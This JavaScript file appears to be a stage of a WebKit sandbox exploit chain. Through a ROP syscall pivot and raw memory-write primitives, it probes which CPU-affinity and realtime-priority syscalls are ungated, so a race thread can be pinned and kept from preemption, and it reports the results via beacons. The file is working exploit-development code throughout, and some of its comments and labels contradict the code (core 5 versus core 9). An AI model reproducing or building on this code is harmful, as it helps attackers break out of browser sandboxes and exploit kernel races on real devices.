// Affinity/priority surface probe (ROP-chain variant): which CPU-pinning or scheduler-control syscall is
// UNGATED in the WebKit sandbox? Each candidate runs through poc_syscall (the proven pivot path); ret=0 is
// SUCCESS (ungated -> usable to pin a core or force RT priority so the race thread is never preempted),
// ret=-1 is failure (gated or bad args). cpuset_setaffinity is known -1; we want ANY sibling that returns 0.
const SYS_GETPID = 20, SYS_THR_SELF = 0x1b0, SYS_SETPRIORITY = 0x60, SYS_SCHED_YIELD = 0x14b;
const SYS_CPUSET = 0x1e4, SYS_CPUSET_GETID = 0x1e5, SYS_CPUSET_SETID = 0x1e6;
const SYS_CPUSET_GETAFFINITY = 0x1e7, SYS_CPUSET_SETAFFINITY = 0x1e8;
const SYS_RTPRIO = 0xa6, SYS_RTPRIO_THREAD = 0x1d2;

let st = null;


function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }
function poc_run() {
  const mask = malloc(16); write64(mask, 0n); write64(mask + 8, 0n); write8(mask, 1 << 5);   // core 5
  const rtp = malloc(4); write16(rtp, 2); write16(rtp + 2, 0);     // {type=RTP_PRIO_REALTIME(2), prio=0}
  const setid = malloc(8); write64(setid, 0n);
  const tidbuf = malloc(8); write64(tidbuf, 0n);

  const seq = [];
  const re = (c) => { seq.push(c); return seq.length; };
  const tests = [
    ['getpid', SYS_GETPID, []],
    ['thr_self', SYS_THR_SELF, [tidbuf]],
    ['cpuset_getaffinity', SYS_CPUSET_GETAFFINITY, [3, 1, -1, 16, mask]],
    ['cpuset_setaff_TID_l3', SYS_CPUSET_SETAFFINITY, [3, 1, -1, 16, mask]],
    ['cpuset_setaff_PID_l3', SYS_CPUSET_SETAFFINITY, [3, 2, -1, 16, mask]],
    ['cpuset_setaff_l1', SYS_CPUSET_SETAFFINITY, [1, 1, -1, 16, mask]],
    ['cpuset_setaff_l2', SYS_CPUSET_SETAFFINITY, [2, 1, -1, 16, mask]],
    ['cpuset_create', SYS_CPUSET, [setid]],
    ['cpuset_getid', SYS_CPUSET_GETID, [3, 1, -1, setid]],
    ['rtprio_thr_SET', SYS_RTPRIO_THREAD, [1, 0, rtp]],
    ['rtprio_SET', SYS_RTPRIO, [1, 0, rtp]],
    ['setpriority_m20', SYS_SETPRIORITY, [0, 0, -20]],
    ['sched_yield', SYS_SCHED_YIELD, []],
  ];
  const slots = [];
  for (const [name, id, a] of tests) slots.push([name, re(poc_syscall(id, a))]);
  // VERIFY the pin actually takes effect: set affinity to core 5, then read it back with getaffinity.
  // Allowed set from getaff was 0x00ea = cores {9,11,13,14,15}. Pin to core 9 (byte1 bit1) — IN the set.
  const mask9 = malloc(16); write64(mask9, 0n); write64(mask9 + 8, 0n); write8(mask9 + 1, 1 << 1);   // core 9
  const back = malloc(16); write64(back, 0n); write64(back + 8, 0n);
  const s_set = re(poc_syscall(SYS_CPUSET_SETAFFINITY, [3, 1, -1, 16, mask9]));
  const s_get = re(poc_syscall(SYS_CPUSET_GETAFFINITY, [3, 1, -1, 16, back]));
  st = { slots, s_set, s_get, back_off: back - native_context.stage.backing };
  return seq;
}

function poc_main() {
  if (!st) { beacon('AFFIN', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  for (const [name, s] of st.slots) { beacon('AFFIN', `${name} ret=${slot(s)}`); flush_beacons(); }
  for (const [name, s] of st.slots) { beacon('AFFIN', `${name} ret=${slot(s)}`); flush_beacons(); }
  let mb = '';
  for (let i = 0; i < 16; i++) mb += stage_view.getUint8(st.back_off + i).toString(16).padStart(2, '0');
  beacon('AFFIN', `VERIFY setaff_core5=${slot(st.s_set)} getaff=${slot(st.s_get)} mask=${mb}`);
  flush_beacons();
  flush_beacons();
}
